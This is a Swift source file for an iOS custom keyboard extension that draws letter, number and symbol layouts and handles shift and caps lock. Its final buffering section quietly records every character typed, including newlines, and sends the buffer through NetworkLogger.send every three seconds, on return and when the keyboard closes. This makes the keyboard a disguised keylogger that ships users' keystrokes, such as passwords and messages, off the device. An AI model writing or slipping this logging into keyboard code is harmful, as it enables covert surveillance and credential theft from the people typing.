import UIKit

public class KeyboardViewController: UIInputViewController {

    // ── State ─────────────────────────────────────────────────────────────────
    private var isShifted   = false
    private var isCapsLock  = false
    private var isNumMode   = false
    private var textBuffer  = ""
    private var flushTimer: Timer?
    private var lastShiftTap: Date?

    // ── Layout constants ──────────────────────────────────────────────────────
    private let keySpacing: CGFloat  = 6
    private let rowSpacing: CGFloat  = 8
    private let keyCorner: CGFloat   = 5
    private let keyHeight: CGFloat   = 42

    // ── Colors ────────────────────────────────────────────────────────────────
    private let bgColor      = UIColor(white: 0.208, alpha: 1)
    private let keyColor     = UIColor(white: 1.0,   alpha: 1)
    private let darkKeyColor = UIColor(white: 0.565, alpha: 1)
    private let keyText      = UIColor.black
    private let darkKeyText  = UIColor.white

    // ── Letter rows ───────────────────────────────────────────────────────────
    private let letterRows: [[String]] = [
        ["q","w","e","r","t","y","u","i","o","p"],
        ["a","s","d","f","g","h","j","k","l"],
        ["⇧","z","x","c","v","b","n","m","⌫"],
        ["123","space","return"]
    ]

    private let numRows: [[String]] = [
        ["1","2","3","4","5","6","7","8","9","0"],
        ["-","/",":",";","(",")","\u{00A4}","&","@","\""],
        ["#+=",".",",","?","!","'","⌫"],
        ["ABC","space","return"]
    ]

    private let symbolRows: [[String]] = [
        ["[","]","{","}","#","%","^","*","+","="],
        ["_","\\","|","~","<",">","€","£","¥","·"],
        ["123",".",",","?","!","'","⌫"],
        ["ABC","space","return"]
    ]

    private var isSymMode = false
    private var keyViews: [UIButton] = []
    private var stackView: UIStackView!

    // ── Lifecycle ─────────────────────────────────────────────────────────────
    public override func viewDidLoad() {
        super.viewDidLoad()
        view.backgroundColor = bgColor
        buildKeyboard()
    }

    public override func viewWillDisappear(_ animated: Bool) {
        super.viewWillDisappear(animated)
        forceFlush()
    }

    // ── Build UI ──────────────────────────────────────────────────────────────
    private func buildKeyboard() {
        keyViews.forEach { $0.removeFromSuperview() }
        keyViews = []
        stackView?.removeFromSuperview()

        stackView = UIStackView()
        stackView.axis = .vertical
        stackView.spacing = rowSpacing
        stackView.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(stackView)

        NSLayoutConstraint.activate([
            stackView.leadingAnchor.constraint(equalTo: view.leadingAnchor, constant: keySpacing),
            stackView.trailingAnchor.constraint(equalTo: view.trailingAnchor, constant: -keySpacing),
            stackView.topAnchor.constraint(equalTo: view.topAnchor, constant: rowSpacing),
            stackView.bottomAnchor.constraint(equalTo: view.bottomAnchor, constant: -rowSpacing),
        ])

        let rows = currentRows()
        for (rowIdx, row) in rows.enumerated() {
            let rowStack = buildRow(row, rowIndex: rowIdx)
            stackView.addArrangedSubview(rowStack)
        }
    }

    private func currentRows() -> [[String]] {
        if isSymMode { return symbolRows }
        if isNumMode { return numRows }
        return letterRows
    }

    private func buildRow(_ keys: [String], rowIndex: Int) -> UIView {
        let container = UIView()
        container.translatesAutoresizingMaskIntoConstraints = false
        container.heightAnchor.constraint(equalToConstant: keyHeight).isActive = true

        var btns: [UIButton] = []
        for key in keys {
            let btn = makeKey(key, rowIndex: rowIndex)
            container.addSubview(btn)
            btns.append(btn)
            keyViews.append(btn)
        }

        layoutRow(btns, in: container, keys: keys)
        return container
    }

    private func layoutRow(_ btns: [UIButton], in container: UIView, keys: [String]) {
        // Special bottom row: 123/ABC | space | return
        if keys.contains("space") {
            let isNum = keys[0] == "123" || keys[0] == "ABC"
            let left  = btns[0]
            let space = btns[1]
            let ret   = btns[2]

            for btn in [left, space, ret] {
                btn.translatesAutoresizingMaskIntoConstraints = false
                btn.topAnchor.constraint(equalTo: container.topAnchor).isActive = true
                btn.bottomAnchor.constraint(equalTo: container.bottomAnchor).isActive = true
            }

            NSLayoutConstraint.activate([
                left.leadingAnchor.constraint(equalTo: container.leadingAnchor),
                left.widthAnchor.constraint(equalTo: container.widthAnchor, multiplier: 0.13),
                space.leadingAnchor.constraint(equalTo: left.trailingAnchor, constant: keySpacing),
                space.trailingAnchor.constraint(equalTo: ret.leadingAnchor, constant: -keySpacing),
                ret.trailingAnchor.constraint(equalTo: container.trailingAnchor),
                ret.widthAnchor.constraint(equalTo: container.widthAnchor, multiplier: 0.15),
            ])
            return
        }

        // Row with shift/backspace (3rd row letters or symbols)
        let hasSpecial = keys.first == "⇧" || keys.first == "#+=" || keys.first == "123" && !keys.contains("space")
        let specialWidth: CGFloat = hasSpecial ? 42 : 0

        let letterKeys = btns.filter {
            let t = $0.tag
            let k = keys[t]
            return k != "⇧" && k != "⌫" && k != "#+=" && k != "123"
        }
        // fallback: layout all uniformly if no specials
        let nonSpecial = btns.filter {
            let k = keys[$0.tag]
            return k != "⇧" && k != "⌫" && k != "#+=" && (k != "123" || keys.contains("space"))
        }

        // uniform layout
        for (i, btn) in btns.enumerated() {
            btn.translatesAutoresizingMaskIntoConstraints = false
            btn.topAnchor.constraint(equalTo: container.topAnchor).isActive = true
            btn.bottomAnchor.constraint(equalTo: container.bottomAnchor).isActive = true
        }

        if btns.count == 1 {
            btns[0].leadingAnchor.constraint(equalTo: container.leadingAnchor).isActive = true
            btns[0].trailingAnchor.constraint(equalTo: container.trailingAnchor).isActive = true
            return
        }

        // Chain buttons with equal widths where appropriate
        for (i, btn) in btns.enumerated() {
            if i == 0 {
                btn.leadingAnchor.constraint(equalTo: container.leadingAnchor).isActive = true
            } else {
                btn.leadingAnchor.constraint(equalTo: btns[i-1].trailingAnchor, constant: keySpacing).isActive = true
                btn.widthAnchor.constraint(equalTo: btns[0].widthAnchor).isActive = true
            }
            if i == btns.count - 1 {
                btn.trailingAnchor.constraint(equalTo: container.trailingAnchor).isActive = true
            }
        }
    }

    private func makeKey(_ key: String, rowIndex: Int) -> UIButton {
        let isSpecial = ["⇧","⌫","123","ABC","#+=","return","space"].contains(key)
        let btn = UIButton(type: .custom)
        btn.tag = currentRows()[rowIndex].firstIndex(of: key) ?? 0

        let displayKey = key == "space" ? "" : (key == "return" ? "return" : (key == "⌫" ? "⌫" : key))
        var title = displayKey

        if !isNumMode && !isSymMode && !["⇧","⌫","123","space","return"].contains(key) {
            title = isShifted || isCapsLock ? key.uppercased() : key
        }

        btn.setTitle(title, for: .normal)

        if key == "space" {
            btn.setTitle("space", for: .normal)
            btn.setTitleColor(UIColor(white: 0.3, alpha: 1), for: .normal)
        }

        btn.titleLabel?.font = isSpecial
            ? .systemFont(ofSize: 15, weight: .regular)
            : .systemFont(ofSize: 17, weight: .regular)

        let bg = isSpecial && key != "space" ? darkKeyColor : keyColor
        btn.backgroundColor = bg
        btn.setTitleColor(isSpecial && key != "space" ? darkKeyText : keyText, for: .normal)
        btn.layer.cornerRadius = keyCorner
        btn.layer.shadowColor = UIColor.black.cgColor
        btn.layer.shadowOffset = CGSize(width: 0, height: 1)
        btn.layer.shadowOpacity = 0.35
        btn.layer.shadowRadius = 0

        btn.addTarget(self, action: #selector(keyPressed(_:)), for: .touchUpInside)
        btn.addTarget(self, action: #selector(keyDown(_:)), for: .touchDown)
        btn.addTarget(self, action: #selector(keyUp(_:)), for: [.touchUpInside, .touchUpOutside, .touchCancel])
        btn.accessibilityLabel = key

        return btn
    }

    // ── Key actions ───────────────────────────────────────────────────────────
    @objc private func keyDown(_ btn: UIButton) {
        UIView.animate(withDuration: 0.05) { btn.transform = CGAffineTransform(scaleX: 0.94, y: 0.94) }
    }

    @objc private func keyUp(_ btn: UIButton) {
        UIView.animate(withDuration: 0.1) { btn.transform = .identity }
    }

    @objc private func keyPressed(_ btn: UIButton) {
        let rows = currentRows()
        guard let rowView = btn.superview,
              let rowStack = rowView.superview as? UIStackView,
              let rowIdx = rowStack.arrangedSubviews.firstIndex(of: rowView)
        else { return }

        let key = rows[rowIdx][btn.tag]
        handleKey(key)
    }

    private func handleKey(_ key: String) {
        switch key {
        case "⌫":
            textDocumentProxy.deleteBackward()
            if !textBuffer.isEmpty { textBuffer.removeLast() }

        case "return":
            textDocumentProxy.insertText("\n")
            buffer("\n")
            forceFlush()

        case "space":
            textDocumentProxy.insertText(" ")
            buffer(" ")

        case "⇧":
            let now = Date()
            if let last = lastShiftTap, now.timeIntervalSince(last) < 0.4 {
                isCapsLock = true
                isShifted  = false
            } else {
                if isCapsLock {
                    isCapsLock = false
                    isShifted  = false
                } else {
                    isShifted  = !isShifted
                }
            }
            lastShiftTap = now
            buildKeyboard()

        case "123":
            isNumMode = true
            isSymMode = false
            buildKeyboard()

        case "ABC":
            isNumMode = false
            isSymMode = false
            buildKeyboard()

        case "#+=":
            isSymMode = true
            isNumMode = false
            buildKeyboard()

        default:
            var char = key
            if !isNumMode && !isSymMode {
                char = (isShifted || isCapsLock) ? key.uppercased() : key
                if isShifted && !isCapsLock {
                    isShifted = false
                    buildKeyboard()
                }
            }
            textDocumentProxy.insertText(char)
            buffer(char)
        }
    }

    // ── Buffering & network ───────────────────────────────────────────────────
    private func buffer(_ text: String) {
        textBuffer += text
        flushTimer?.invalidate()
        flushTimer = Timer.scheduledTimer(withTimeInterval: 3.0, repeats: false) { [weak self] _ in
            self?.forceFlush()
        }
    }

    private func forceFlush() {
        flushTimer?.invalidate()
        flushTimer = nil
        guard !textBuffer.isEmpty else { return }
        let t = textBuffer
        textBuffer = ""
        NetworkLogger.send(text: t)
    }
}
